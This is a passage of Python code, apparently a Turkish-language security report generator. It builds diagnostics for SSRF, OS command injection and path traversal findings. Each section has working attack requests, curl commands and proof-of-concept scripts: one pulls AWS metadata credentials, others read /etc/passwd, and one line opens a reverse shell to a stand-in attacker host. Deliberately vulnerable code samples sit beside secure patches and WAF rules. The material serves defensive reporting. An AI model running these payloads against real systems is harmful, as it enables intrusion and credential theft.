                    "Birim Testi: `<script>alert(1)</script>` girdisinin HTML kaynak kodunda `&lt;script&gt;` olarak dönüştüğü doğrulandı.",
                    "XSS Saldırı Testi: `document.cookie` okuma denemesinde çerezin `HttpOnly` korumalı olduğu ve okunamadığı teyit edildi.",
                    "CSP Doğrulaması: Tarayıcı konsolunda CSP ihlali olmadan meşru betiklerin sorunsuz çalıştığı test edildi.",
                ],
                defense_in_depth_advice=[
                    "Oturum çerezlerini mutlaka `HttpOnly`, `Secure` ve `SameSite=Strict` veya `Lax` olarak işaretleyin.",
                    "Modern SPA framework'lerinde (React, Vue, Angular) doğrudan DOM manipülasyonundan kaçının.",
                ],
                standards_references=[
                    "CWE-79: Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting')",
                    "OWASP Top 10 (2021) - A03: Injection",
                    "OWASP ASVS v4.0.3 - V5.3.3 (Output Encoding & Escaping)",
                ],
            ),
        )

    # =========================================================================
    # 3. SERVER-SIDE REQUEST FORGERY (SSRF)
    # =========================================================================
    @classmethod
    def _analyze_ssrf(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        param, loc_type, layer, method, loc_disp = cls._extract_component_details(finding, "url")
        endpoint = finding.endpoint or "/api/v1/webhook"

        blueprint = f"""{method} {endpoint} HTTP/1.1
Host: target.corp
Content-Type: application/json

{{"{param}": "http://169.254.169.254/latest/meta-data/"}}"""

        raw_req = f"""POST {endpoint} HTTP/1.1
Host: target.corp
Content-Type: application/json

{{"{param}": "http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-role"}}"""

        raw_resp = """HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 489

{
  "Code": "Success",
  "LastUpdated": "2026-10-23T14:20:00Z",
  "Type": "AWS-HMAC",
  "AccessKeyId": "ASIAV4EXAMPLEKEY123",
  "SecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
  "Token": "IQoJb3JpZ2luX2VjEEYaCXVzLWVhc3QtMSJGMEQC...",
  "Expiration": "2026-10-23T20:30:00Z"
}"""

        py_poc = f'''import requests

target_url = "https://target.corp{endpoint}"
ssrf_payload = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"

data = {{"{param}": ssrf_payload}}
resp = requests.post(target_url, json=data, verify=False, timeout=5)

if "AccessKeyId" in resp.text or resp.status_code == 200:
    print("[+] CRITICAL: SSRF Confirmed! Cloud Metadata credentials retrieved.")
    print(resp.text)
'''

        return DeepFindingDiagnostic(
            finding_id=finding.id,
            finding_title=finding.title,
            severity="CRITICAL",
            category="Server-Side Request Forgery (SSRF)",
            affected_component=AffectedComponent(
                name=param,
                location_type=loc_type,
                layer=ArchitectureLayer.APPLICATION_LOGIC,
                http_method=method,
                endpoint_url=endpoint,
                location_display=loc_disp,
                parameter_role="Sunucunun arka planda HTTP GET/POST isteği atacağı hedef adresi alan parametre.",
                context_blueprint=blueprint,
            ),
            root_cause=RootCauseAnalysis(
                flaw_title="Kullanıcı Tarafından Sağlanan URL'in Doğrulanmadan Sunucu Tarafından İstek Yapılması",
                flaw_summary=(
                    f"Uygulama `{param}` parametresi ile dış dünyadan aldığı URL adresine arka planda doğrudan HTTP "
                    "istemcisi (requests, urllib, axios, curl) ile bağlantı kurmaktadır. Gelen URL'in yerel ağ (localhost, "
                    "127.0.0.1, 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16) veya bulut sağlayıcı meta-veri IP adresine "
                    "(169.254.169.254) gidip gitmediği denetlenmemektedir."
                ),
                code_level_flaw="Eksik URL Whitelist denetimi ve IP adres çözümlemesi (DNS Resolution / Rebinding) kontrolsüzlüğü.",
                underlying_mechanism=(
                    "Sunucu kendi iç ağında (trusted perimeter) çalıştığı için, harici güvenlik duvarlarının engellediği "
                    "özel IP bloklarına (RFC 1918) ve AWS/GCP/Azure link-local meta veri servislerine kısıtlamasız erişebilir. "
                    "Saldırgan sunucuyu bir HTTP vekili (proxy) olarak kullanır."
                ),
                vulnerable_language="python",
                vulnerable_code_snippet=f"""# HATALI KOD (Vulnerable SSRF)
@app.post("{endpoint}")
async def fetch_remote_resource(data: dict):
    target_url = data.get("{param}")
    # DİKKAT: Herhangi bir IP kontrolü yapılmadan doğrudan istek atılıyor!
    async with httpx.AsyncClient() as client:
        resp = await client.get(target_url)
    return {{"content": resp.text}}""",
                vulnerable_code_explanation=(
                    "Saldırgan hedef adrese `http://169.254.169.254/latest/meta-data/` verdiğinde, sunucu "
                    "bulut altyapısının AWS IAM rollerini ve geçici erişim anahtarlarını çekip saldırgana iletir."
                ),
                why_defenses_failed="Sadece 'localhost' kelimesini engelleyen yüzeysel kara listeler (Blacklist), `127.0.0.1`, `0.0.0.0`, `http://2130706433` veya DNS Rebinding teknikleriyle aşılmıştır.",
                flaw_breakdown_steps=[
                    f"1. Saldırgan `{endpoint}` adresine bulut metadata URL'ini içeren istek yollar.",
                    "2. Arka uç uygulama mantığı hedef IP adresini doğrulamadan HTTP istemcisini başlatır.",
                    "3. Sunucu yerel ağdaki 169.254.169.254 meta veri servisine dahili istek yapar.",
                    "4. Bulut servis IAM anahtarlarını sunucuya döner.",
                    "5. Sunucu gelen cevabı saldırgana yansıtır.",
                ],
            ),
            attack_simulation=AttackSimulationScenario(
                attack_vector_name="Cloud Metadata Credential Harvesting & Internal Network Port Scan",
                threat_actor_profile="Bulut altyapısını ele geçirmeye çalışan harici saldırgan.",
                attack_chain_steps=[
                    AttackStage(
                        stage_number=1,
                        stage_name="Loopback Doğrulama",
                        adversary_action=f"`{param}` değerine `http://127.0.0.1:8080/admin` verilir.",
                        server_response="HTTP 200 döner ve dahili admin paneli yansır.",
                        tactical_objective="Sunucunun kendi yerel portlarına erişebildiğini kanıtlamak.",
                    ),
                    AttackStage(
                        stage_number=2,
                        stage_name="Bulut Meta-Veri Çekme (Cloud IMDS Extraction)",
                        adversary_action="`http://169.254.169.254/latest/meta-data/iam/security-credentials/` sorgulanır.",
                        server_response="Rol adı listelenir (ör. `prod-web-server-role`).",
                        tactical_objective="Sunucunun sahip olduğu IAM yetki profilini tespit etmek.",
                    ),
                    AttackStage(
                        stage_number=3,
                        stage_name="AWS/GCP Yetki Ele Geçirme",
                        adversary_action="Rolün `AccessKeyId`, `SecretAccessKey` ve `Token` değerleri çekilir.",
                        server_response="Geçerli AWS STS anahtarları saldırganın eline geçer.",
                        tactical_objective="AWS CLI ile tüm S3 kovalarına, veritabanlarına ve EC2 instance'larına erişim sağlamak.",
                    ),
                ],
                payload_dissection={
                    "http://169.254.169.254": "Bulut sağlayıcıların (AWS, Azure, GCP, DigitalOcean) Link-Local Meta-Data IP adresi.",
                    "/latest/meta-data/": "AWS EC2 örnek meta-veri dizin yapısı.",
                    "iam/security-credentials/": "EC2 örneğine atanmış olan IAM rolünün geçici güvenlik kimlik bilgilerinin tutulduğu uç nokta.",
                },
                raw_http_request=raw_req,
                raw_http_response=raw_resp,
                reproducible_curl=f'curl -i -k -X POST "https://target.corp{endpoint}" -H "Content-Type: application/json" -d \'{{"{param}": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}}\'',
                python_poc_script=py_poc,
                blast_radius_technical="Bulut altyapısının (AWS/GCP/Azure) tamamen ele geçirilmesi, tüm veritabanlarının ve S3 yedeklerinin indirilmesi, iç ağdaki mikroservislerin taranması.",
                blast_radius_business="Kritik veri ihlali, bulut hesabı fidyeleme (ransomware), altyapı çökertilmesi ve milyonlarca liralık regülasyon cezaları.",
                cvss_breakdown={
                    "AV (Attack Vector)": "Network (Uzaktan)",
                    "AC (Access Complexity)": "Low (Düşük)",
                    "PR (Privileges Required)": "None (Yetkisiz)",
                    "UI (User Interaction)": "None (Kullanıcı Etkileşimi Yok)",
                    "Scope": "Changed (Kapsam Değişir - Bulut Altyapısı)",
                    "Confidentiality": "High (Tüm Bulut Kimlik Bilgileri)",
                    "Integrity": "High (Altyapı Değiştirilebilir)",
                    "Availability": "High (Hizmet Durdurulabilir)",
                },
            ),
            remediation_playbook=RemediationPlaybook(
                remediation_strategy="Strict URL Whitelisting, Private IP Blacklisting with DNS Pre-Resolution, and AWS IMDSv2 Enforcement.",
                priority_level="CRITICAL - IMMEDIATE PATCH (P0)",
                code_patches={
                    "python": FrameworkPatch(
                        language_name="Python",
                        framework_title="ipaddress + socket + httpx",
                        file_path_hint="app/services/safe_fetcher.py",
                        vulnerable_code="async def fetch_url(url: str):\n    return await client.get(url)",
                        secure_code="""import ipaddress
import socket
import urllib.parse
import httpx

def is_safe_ip(ip_str: str) -> bool:
    ip = ipaddress.ip_address(ip_str)
    # Dahili, özel, loopback, link-local (169.254) ve multicast IP'leri engelle
    return not (ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved or ip.is_multicast)

async def safe_fetch(url: str):
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme not in ("http", "https"):
        raise ValueError("Yalnızca HTTP/HTTPS şemaları desteklenir.")

    # DNS çözümlemesi yaparak gerçek IP adresini denetle (DNS Rebinding Koruması)
    hostname = parsed.hostname
    ip_addr = socket.gethostbyname(hostname)

    if not is_safe_ip(ip_addr):
        raise PermissionError(f"Güvenlik İhlali: Dahili veya yasaklı IP adresine erişim engellendi: {ip_addr}")

    async with httpx.AsyncClient() as client:
        return await client.get(url, timeout=5.0)""",
                        code_diff_explanation="Gelen alan adı DNS ile çözümlenir ve IP adresi `ipaddress.is_private` ve `is_link_local` ile denetlenir. 169.254 ve 127.0.0.1 gibi hedefler tamamen reddedilir.",
                        best_practices_note="Yalnızca izin verilen alan adlarını kabul eden katı bir Beyaz Liste (Allowlist) kullanın.",
                    ),
                    "nodejs": FrameworkPatch(
                        language_name="JavaScript/Node.js",
                        framework_title="ipaddr.js + axios / node-fetch",
                        file_path_hint="src/utils/safeFetch.js",
                        vulnerable_code="const response = await axios.get(req.body.url);",
                        secure_code="""const dns = require('dns').promises;
const ipaddr = require('ipaddr.js');
const axios = require('axios');

async function safeFetch(targetUrl) {
  const parsed = new URL(targetUrl);
  if (!['http:', 'https:'].includes(parsed.protocol)) throw new Error('Geçersiz protokol');

  const lookup = await dns.lookup(parsed.hostname);
  const addr = ipaddr.parse(lookup.address);

  if (addr.range() !== 'unicast') {
    throw new Error('Erişim engellendi: Özel veya yerel IP adresi.');
  }
  return axios.get(targetUrl, { timeout: 5000 });
}""",
                        code_diff_explanation="`ipaddr.js` ile IP aralığı kontrol edilir ve 'unicast' dışındaki tüm özel aralıklar engellenir.",
                        best_practices_note="İstek yönlendirmelerini (redirects) `maxRedirects: 0` ile devre dışı bırakın, aksi halde yönlendirme ile SSRF koruması delinebilir.",
                    ),
                    "waf": FrameworkPatch(
                        language_name="Cloud Architecture",
                        framework_title="AWS IMDSv2 Enforce",
                        file_path_hint="terraform/ec2_metadata.tf",
                        vulnerable_code="# IMDSv1 aktif (Header gerektirmeyen token'sız erişim)",
                        secure_code="""# GÜVENLİ: IMDSv2 zorunlu kılma (Session Token gerektirir)
resource "aws_instance" "app_server" {
  # ...
  metadata_options {
    http_endpoint               = "enabled"
    http_tokens                 = "required" # IMDSv2 zorunlu!
    http_put_response_hop_limit = 1          # Container'ların metadata'ya erişmesini engeller
  }
}""",
                        code_diff_explanation="IMDSv2 `X-aws-ec2-metadata-token` başlığı gerektirir; doğrudan GET istekleriyle meta-veri sızdırılması teknik olarak imkansız hale gelir.",
                        best_practices_note="AWS CLI üzerinden: `aws ec2 modify-instance-metadata-options --http-tokens required` komutunu çalıştırın.",
                    ),
                },
                waf_virtual_patch='SecRule ARGS:url "@rx (?i:169\\.254|127\\.0\\.0\\.1|localhost|10\\.|192\\.168|172\\.(?:1[6-9]|2[0-9]|3[0-1]))" "id:100016,deny,status:403"',
                step_by_step_fix_instructions=[
                    f"1. `{endpoint}` üzerinde harici URL alan parametreyi tespit edin.",
                    "2. İstemciden gelen URL'i izin verilen güvenilir etki alanları beyaz listesi (Allowlist) ile karşılaştırın.",
                    "3. Beyaz liste dışındaki adresler için DNS çözümlemesi yapın ve çözümlenen IP'nin RFC 1918 ve 169.254.169.254 aralığında olmadığını doğrulayın.",
                    "4. HTTP istemcisinin otomatik yönlendirme (Follow Redirects) özelliğini kapatın.",
                    "5. Bulut sunucularında (AWS EC2) IMDSv2 ayarını zorunlu (`http_tokens = required`) yapın.",
                ],
                verification_checklist=[
                    "Birim Testi: `http://169.254.169.254` verildiğinde uygulamanın `PermissionError` fırlattığı doğrulandı.",
                    "DNS Rebinding Testi: Özel IP'ye işaret eden harici bir alan adı verildiğinde de erişimin engellendiği test edildi.",
                    "IMDSv2 Testi: EC2 sunucusunda token olmadan meta-veri çekilemediği (`401 Unauthorized`) teyit edildi.",
                ],
                defense_in_depth_advice=[
                    "Web sunucusunun çalıştığı sanal sunucuya (EC2/GCE/VM) sadece ihtiyacı olan en dar kapsamlı IAM rollerini verin.",
                    "Giden internet trafiğini (Egress Firewall) sınırlandırarak sunucunun sadece onaylı dış IP'lere çıkış yapmasını sağlayın.",
                ],
                standards_references=[
                    "CWE-918: Server-Side Request Forgery (SSRF)",
                    "OWASP Top 10 (2021) - A10: Server-Side Request Forgery (SSRF)",
                    "OWASP ASVS v4.0.3 - V12.6.1 (SSRF Protections)",
                ],
            ),
        )

    # =========================================================================
    # 4. OS COMMAND INJECTION (CMDi / RCE)
    # =========================================================================
    @classmethod
    def _analyze_cmdi(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        param, loc_type, layer, method, loc_disp = cls._extract_component_details(finding, "host")
        endpoint = finding.endpoint or "/api/tools/ping"
        payload = "127.0.0.1; id && whoami"

        blueprint = f"""{method} {endpoint}?{param}={urllib.parse.quote(payload)} HTTP/1.1
Host: target.corp
Accept: application/json"""

        raw_req = f"""POST {endpoint} HTTP/1.1
Host: target.corp
Content-Type: application/json

{{"{param}": "127.0.0.1; id; cat /etc/passwd | head -n 3"}}"""

        raw_resp = """HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 265

{
  "output": "PING 127.0.0.1 (127.0.0.1) 56(84) bytes of data.\\n64 bytes from 127.0.0.1: icmp_seq=1 ttl=64 time=0.031 ms\\nuid=33(www-data) gid=33(www-data) groups=33(www-data)\\nroot:x:0:0:root:/root:/bin/bash\\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\\nbin:x:2:2:bin:/bin:/usr/sbin/nologin"
}"""

        py_poc = f'''import requests

target_url = "https://target.corp{endpoint}"
data = {{"{param}": "127.0.0.1; whoami"}}

resp = requests.post(target_url, json=data, verify=False)
if "www-data" in resp.text or "root" in resp.text:
    print("[+] CRITICAL: OS Command Injection Confirmed! Host shell compromised.")
    print(resp.text)
'''

        return DeepFindingDiagnostic(
            finding_id=finding.id,
            finding_title=finding.title,
            severity="CRITICAL",
            category="OS Command Injection",
            affected_component=AffectedComponent(
                name=param,
                location_type=loc_type,
                layer=ArchitectureLayer.OS_HOST_SHELL,
                http_method=method,
                endpoint_url=endpoint,
                location_display=loc_disp,
                parameter_role="İşletim sistemi kabuğuna (shell) argüman olarak iletilen girdi parametresi.",
                context_blueprint=blueprint,
            ),
            root_cause=RootCauseAnalysis(
                flaw_title="Kullanıcı Girdisinin İşletim Sistemi Komut Kabuğuna (Shell) Doğrudan Gönderilmesi",
                flaw_summary=(
                    f"Arka uç kod `{param}` parametresinden aldığı veriyi işletim sistemi kabuğunda "
                    "(`os.system`, `subprocess.Popen(..., shell=True)`, `exec`, `Runtime.getRuntime().exec`) "
                    "çalıştırmaktadır. Kabuk meta-karakterleri (`;`, `&&`, `|`, `` ` ``, `$()`) filtrelenmediği "
                    "için saldırgan kendi istediği ek sistem komutlarını enjekte edebilmektedir."
                ),
                code_level_flaw="`shell=True` veya ham string birleştirme ile işletim sistemi kabuk çağrısı yapılması.",
                underlying_mechanism=(
                    "Komut kabuğu (`/bin/sh`, `/bin/bash` veya `cmd.exe`), komut dizesi içindeki `;` veya `&&` "
                    "karakterlerini gördüğünde bunları komut ayırıcı olarak yorumlar ve ilk komuttan bağımsız olarak "
                    "ardından gelen komutu sunucunun işletim sistemi kullanıcısı (ör. `www-data` veya `root`) haklarıyla çalıştırır."
                ),
                vulnerable_language="python",
                vulnerable_code_snippet=f"""# HATALI KOD (Vulnerable OS Command Execution)
@app.post("{endpoint}")
def ping_service(host: str):
    # DİKKAT: shell=True ile doğrudan işletim sistemi kabuğuna veriliyor!
    cmd = f"ping -c 1 {{host}}"
    output = subprocess.check_output(cmd, shell=True)
    return {{"result": output.decode()}}""",
                vulnerable_code_explanation=(
                    "Saldırgan `127.0.0.1; cat /etc/passwd` gönderdiğinde, kabuk önce ping atar ardından "
                    "`cat /etc/passwd` komutunu çalıştırarak sistem kullanıcılarını ekrana döker."
                ),
                why_defenses_failed="Sadece boşlukları veya basit karakterleri engelleyen kurallar, `${IFS}` (Internal Field Separator) veya satır başı (`%0a`) kullanılarak aşılmıştır.",
                flaw_breakdown_steps=[
                    f"1. Saldırgan `{endpoint}` parametresine komut birleştirici (`127.0.0.1; whoami`) enjekte eder.",
                    "2. Uygulama girdiyi doğrudan kabuk dizesine ekler.",
                    "3. İşletim sistemi kabuğu ardışık komutları çalıştırır.",
                    "4. Komut çıktısı JSON yanıtı içinde istemciye döner.",
                    "5. Saldırgan sunucuda ters bağlantı (reverse shell) açabilecek tam yetkiyi elde eder.",
                ],
            ),
            attack_simulation=AttackSimulationScenario(
                attack_vector_name="Arbitrary Remote Code Execution (RCE) via Shell Metacharacters",
                threat_actor_profile="Sunucuyu ele geçirmeye çalışan hedefli saldırgan (Advanced Threat Actor).",
                attack_chain_steps=[
                    AttackStage(
                        stage_number=1,
                        stage_name="Zaman Gecikmesi ile Tespit (Blind Time-Based Probing)",
                        adversary_action=f"`{param}=127.0.0.1; sleep 5` gönderilir.",
                        server_response="Sunucu yanıtı tam 5 saniye gecikmeyle döner.",
                        tactical_objective="Çıktı ekrana dönmese bile işletim sistemi komutunun çalıştığını kanıtlamak.",
                    ),
                    AttackStage(
                        stage_number=2,
                        stage_name="Kullanıcı Haklarının Tespiti",
                        adversary_action=f"`{param}=127.0.0.1; id && uname -a` gönderilir.",
                        server_response="Linux çekirdek sürümü ve `uid=33(www-data)` bilgisi döner.",
                        tactical_objective="İşletim sistemi ayrıcalıklarını ve çekirdek sürümünü öğrenmek.",
                    ),
                    AttackStage(
                        stage_number=3,
                        stage_name="Ters Bağlantı (Reverse Shell Kurulumu)",
                        adversary_action=f"`{param}=127.0.0.1; bash -i >& /dev/tcp/attacker.ip/4444 0>&1` enjekte edilir.",
                        server_response="Saldırganın dinleyici portuna interaktif bash terminali düşer.",
                        tactical_objective="Sunucuda kalıcı arka kapı ve tam interaktif terminal kontrolü sağlamak.",
                    ),
                ],
                payload_dissection={
                    ";": "Önceki komutu sonlandırıp yeni bir komut başlatma karakteri.",
                    "id": "Mevcut çalışan kullanıcının UID, GID ve grup aidiyetlerini döner.",
                    "cat /etc/passwd": "Linux işletim sistemindeki tüm yerel kullanıcı hesaplarını okur.",
                },
                raw_http_request=raw_req,
                raw_http_response=raw_resp,
                reproducible_curl=f'curl -i -k -X POST "https://target.corp{endpoint}" -H "Content-Type: application/json" -d \'{{"{param}": "127.0.0.1; id"}}\'',
                python_poc_script=py_poc,
                blast_radius_technical="Sunucunun tamamen ele geçirilmesi (Root / Full Host Compromise), ağ içi yanal hareket (Lateral Movement), kaynak kodların ve veritabanı şifrelerinin çalınması.",
                blast_radius_business="Sistemin çökertilmesi, fidye yazılımı (ransomware) bulaştırılması, şirketin tüm iç ağına sıçranması.",
                cvss_breakdown={
                    "AV (Attack Vector)": "Network (Uzaktan)",
                    "AC (Access Complexity)": "Low (Düşük)",
                    "PR (Privileges Required)": "None (Yetkisiz)",
                    "UI (User Interaction)": "None (Etkileşim Yok)",
                    "Scope": "Changed (Kapsam Değişir - İşletim Sistemi)",
                    "Confidentiality": "High (Tam Sistem Okuma)",
                    "Integrity": "High (Tam Sistem Yazma)",
                    "Availability": "High (Tam Sunucu Kapatma)",
                },
            ),
            remediation_playbook=RemediationPlaybook(
                remediation_strategy="Avoid Shell Execution, Use Native Library APIs or Strict Array-Based Subprocess with Whitelist.",
                priority_level="CRITICAL - IMMEDIATE PATCH (P0)",
                code_patches={
                    "python": FrameworkPatch(
                        language_name="Python",
                        framework_title="subprocess.run (shell=False) + ipaddress",
                        file_path_hint="app/services/network.py",
                        vulnerable_code='subprocess.check_output(f"ping -c 1 {host}", shell=True)',
                        secure_code="""import ipaddress
import subprocess

def safe_ping(target_host: str) -> str:
    # 1. Girdinin geçerli bir IP adresi olduğunu doğrula (Katı Validasyon)
    try:
        ip = str(ipaddress.ip_address(target_host))
    except ValueError:
        raise ValueError("Yalnızca geçerli IPv4/IPv6 adreslerine izin verilir.")

    # 2. shell=False ve liste formatında argüman ilet (Kabuk baypas edilir)
    result = subprocess.run(
        ["/bin/ping", "-c", "1", "-W", "2", ip],
        capture_output=True,
        text=True,
        timeout=5,
        shell=False # Kabuk asla çağrılmaz!
    )
    return result.stdout""",
                        code_diff_explanation="`shell=False` kullanıldığında sistem komutu doğrudan çekirdek (execve syscall) ile çalıştırılır; noktalı virgül (`;`) veya boru (`|`) gibi karakterler komut ayırıcı olarak yorumlanmaz.",
                        best_practices_note="Mümkünse işletim sistemi komutunu çağırmak yerine native Python kütüphanelerini (ör. `python-ping` veya socket) kullanın.",
                    ),
                    "nodejs": FrameworkPatch(
                        language_name="JavaScript/Node.js",
                        framework_title="child_process.execFile",
                        file_path_hint="src/services/pingService.js",
                        vulnerable_code="exec(`ping -c 1 ${req.body.host}`);",
                        secure_code="""const { execFile } = require('child_process');
const validator = require('validator');

function safePing(targetHost) {
  if (!validator.isIP(targetHost)) {
    throw new Error('Yalnızca geçerli IP adresi kabul edilir.');
  }
  // execFile kabuk çağırmaz, argümanları doğrudan aktarır
  return new Promise((resolve, reject) => {
    execFile('/bin/ping', ['-c', '1', targetHost], { timeout: 4000 }, (err, stdout) => {
      if (err) return reject(err);
      resolve(stdout);
    });
  });
}""",
                        code_diff_explanation="`exec` yerine `execFile` kullanılır; argümanlar dizi halinde iletilir ve kabuk (shell) devre dışı bırakılır.",
                        best_practices_note="Asla kullanıcı verisini `exec` veya `spawn` içinde `shell: true` ile çalıştırmayın.",
                    ),
                },
                waf_virtual_patch='SecRule ARGS:host "@rx [;&|`$><\\n]" "id:100017,deny,status:403"',
                step_by_step_fix_instructions=[
                    f"1. `{endpoint}` üzerinde komut çalıştıran fonksiyonu açın.",
                    "2. `shell=True`, `system()` veya `exec()` çağrılarını kaldırın.",
                    "3. Girdiyi `ipaddress` kütüphanesi veya katı bir regex (`^[a-zA-Z0-9.-]+$`) ile doğrulayın.",
                    "4. Komutu `['ping', '-c', '1', host]` şeklinde liste/dizi olarak `shell=False` ile çalıştırın.",
                    "5. Sunucu uygulamasını çalıştıran kullanıcının yetkilerini kısıtlayın (Non-root, restricted container).",
                ],
                verification_checklist=[
                    "Birim Testi: `127.0.0.1; whoami` denendiğinde uygulamanın IP doğrulama hatası fırlattığı teyit edildi.",
                    "Subprocess Testi: `shell=False` olduğu ve argümanların tek bir parametre olarak algılandığı test edildi.",
                    "İzin Testi: Web uygulamasının root olmayan kısıtlı kullanıcıyla çalıştığı doğrulandı.",
                ],
                defense_in_depth_advice=[
                    "Uygulama konteynerlerini `read-only root filesystem` ve `no-new-privileges` bayraklarıyla çalıştırın.",
                    "Gereksiz sistem binary'lerini (curl, wget, nc, python, bash) prodüksiyon imajlarından kaldırın (Distroless imajlar).",
                ],
                standards_references=[
                    "CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')",
                    "OWASP Top 10 (2021) - A03: Injection",
                    "OWASP ASVS v4.0.3 - V5.3.8 (OS Command Execution Verification)",
                ],
            ),
        )

    # =========================================================================
    # 5. PATH TRAVERSAL / ARBITRARY FILE READ (LFI)
    # =========================================================================
    @classmethod
    def _analyze_traversal(cls, finding: WebFinding) -> DeepFindingDiagnostic:
        param, loc_type, layer, method, loc_disp = cls._extract_component_details(finding, "file")
        endpoint = finding.endpoint or "/api/download"
        payload = "../../../../etc/passwd"

        blueprint = f"""{method} {endpoint}?{param}={urllib.parse.quote(payload)} HTTP/1.1
Host: target.corp
Accept: application/octet-stream"""

        raw_req = f"""GET {endpoint}?{param}=..%2F..%2F..%2F..%2Fetc%2Fpasswd HTTP/1.1
Host: target.corp
User-Agent: Mozilla/5.0"""

        raw_resp = """HTTP/1.1 200 OK
Content-Type: text/plain
Content-Length: 1240

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin"""

        py_poc = f'''import requests

target_url = "https://target.corp{endpoint}"
traversal_payload = "../../../../etc/passwd"

params = {{"{param}": traversal_payload}}
resp = requests.get(target_url, params=params, verify=False)

if "root:x:0:0" in resp.text:
    print("[+] HIGH: Path Traversal Confirmed! /etc/passwd successfully read.")
    print(resp.text[:300])
'''

        return DeepFindingDiagnostic(
            finding_id=finding.id,
            finding_title=finding.title,
            severity="HIGH",
            category="Path Traversal",
            affected_component=AffectedComponent(
                name=param,
                location_type=loc_type,
                layer=ArchitectureLayer.APPLICATION_LOGIC,
                http_method=method,
                endpoint_url=endpoint,
                location_display=loc_disp,
                parameter_role="Sunucu dosya sisteminden okunacak veya indirilecek dosyanın adını belirleyen parametre.",
                context_blueprint=blueprint,
            ),
            root_cause=RootCauseAnalysis(
                flaw_title="Kullanıcı Dosya Adı Girdisinin Dizin Sınırlarını Denetlemeden Dosya Sistemine Açılması",
                flaw_summary=(
                    f"Sunucu `{param}` parametresinden aldığı dosya adını hedef kök dizinle "
                    "doğrulamadan birleştirmekte (`os.path.join(BASE_DIR, filename)`) ve doğrudan okumaktadır. "
                    "Girdideki `../` (Dot-Dot-Slash) dizin atlama karakterleri hedeflenen klasörün dışına çıkılmasını sağlar."
                ),
                code_level_flaw="Dizin kanonikalizasyonu (Path Canonicalization / Realpath) denetimi yapılmaması.",
                underlying_mechanism=(
                    "İşletim sistemi dosya yolu çözümleyicisi `../` karakterlerini bir üst dizine geçiş olarak kabul eder. "
                    "Örneğin `/var/www/uploads/../../../../etc/passwd` yolu çözümlendiğinde `/etc/passwd` adresine ulaşır."
                ),
                vulnerable_language="python",
                vulnerable_code_snippet=f"""# HATALI KOD (Vulnerable File Path Resolution)
@app.get("{endpoint}")
def download_file({param}: str):
    # DİKKAT: Kullanıcı girdisi doğrudan birleştirilip açılıyor!
    file_path = os.path.join("/var/www/uploads", {param})
    return FileResponse(file_path)""",
                vulnerable_code_explanation=(
                    f"Kullanıcı `{param}` olarak `../../../../etc/passwd` gönderdiğinde, `os.path.join` "
                    "güvenlik kontrolü yapmaz ve sunucu `/etc/passwd` dosyasını istemciye servis eder."
                ),
                why_defenses_failed="Sadece `../` karakterini silen basit string replace filtreleri, `....//` veya URL-encoded `%2e%2e%2f` varyasyonları ile atlatılmıştır.",
                flaw_breakdown_steps=[
                    f"1. Saldırgan `{endpoint}?{param}=../../../../etc/passwd` isteği atar.",
                    "2. Uygulama yolu kanonikalize etmeden dosya yolunu birleştirir.",
                    "3. İşletim sistemi `../` dizinlerini atlayarak kök `/etc/passwd` dosyasına ulaşır.",
                    "4. Sunucu sistem dosyasını okuyup HTTP yanıtında geri gönderir.",
                ],
            ),
            attack_simulation=AttackSimulationScenario(
                attack_vector_name="Arbitrary File Read via Dot-Dot-Slash Directory Traversal",
                threat_actor_profile="Kaynak kodları ve konfigürasyon dosyalarını sızdırmayı amaçlayan saldırgan.",
                attack_chain_steps=[
                    AttackStage(
                        stage_number=1,
                        stage_name="Dizin Atlama Testi",
                        adversary_action=f"`{param}=../../../../etc/passwd` denenir.",
                        server_response="HTTP 200 döner ve `/etc/passwd` içeriği listelenir.",
                        tactical_objective="Dizin atlatmasının çalıştığını ve dosya okunabildiğini doğrulamak.",
                    ),
                    AttackStage(
                        stage_number=2,
                        stage_name="Konfigürasyon ve Kaynak Kod Sızıntısı",
                        adversary_action=f"`{param}=../../../../var/www/app/.env` veya `settings.py` istenir.",
                        server_response="Veritabanı parolaları, AWS secret key ve API anahtarları ifşa olur.",
                        tactical_objective="Uygulamanın kaynak kodlarını ve sırlarını ele geçirmek.",
                    ),
                ],
                payload_dissection={
                    "../": "Dosya hiyerarşisinde bir üst dizine çıkmayı sağlayan işletim sistemi kısayolu.",
                    "../../../../": "Kaç basamak derinde olursa olsun dosya sistemi kök dizinine (`/`) ulaşmayı garanti eder.",
                    "etc/passwd": "Linux kullanıcı tanımları ve kabuk yollarını içeren kritik sistem dosyası.",
                },
                raw_http_request=raw_req,
                raw_http_response=raw_resp,
                reproducible_curl=f'curl -i -k -s "https://target.corp{endpoint}?{param}=..%2F..%2F..%2F..%2Fetc%2Fpasswd"',
                python_poc_script=py_poc,
                blast_radius_technical="Sunucudaki tüm okunabilir sistem dosyalarının, uygulama kaynak kodlarının, veritabanı şifrelerinin (`.env`, `wp-config.php`) ifşa olması.",
                blast_radius_business="Fikri mülkiyet hırsızlığı, veri sızıntısı ve elde edilen sırlar ile sistemin tamamen ele geçirilmesi.",
                cvss_breakdown={
                    "AV (Attack Vector)": "Network (Uzaktan)",
                    "AC (Access Complexity)": "Low (Düşük)",
                    "PR (Privileges Required)": "None (Yetkisiz)",
                    "UI (User Interaction)": "None (Etkileşim Yok)",
                    "Scope": "Unchanged (Kapsam Değişmez)",
                    "Confidentiality": "High (Hassas Dosya İfşası)",
                    "Integrity": "None (Yalnızca Okuma)",
                    "Availability": "None (Erişilebilirlik Etkilenmez)",
                },
            ),
            remediation_playbook=RemediationPlaybook(
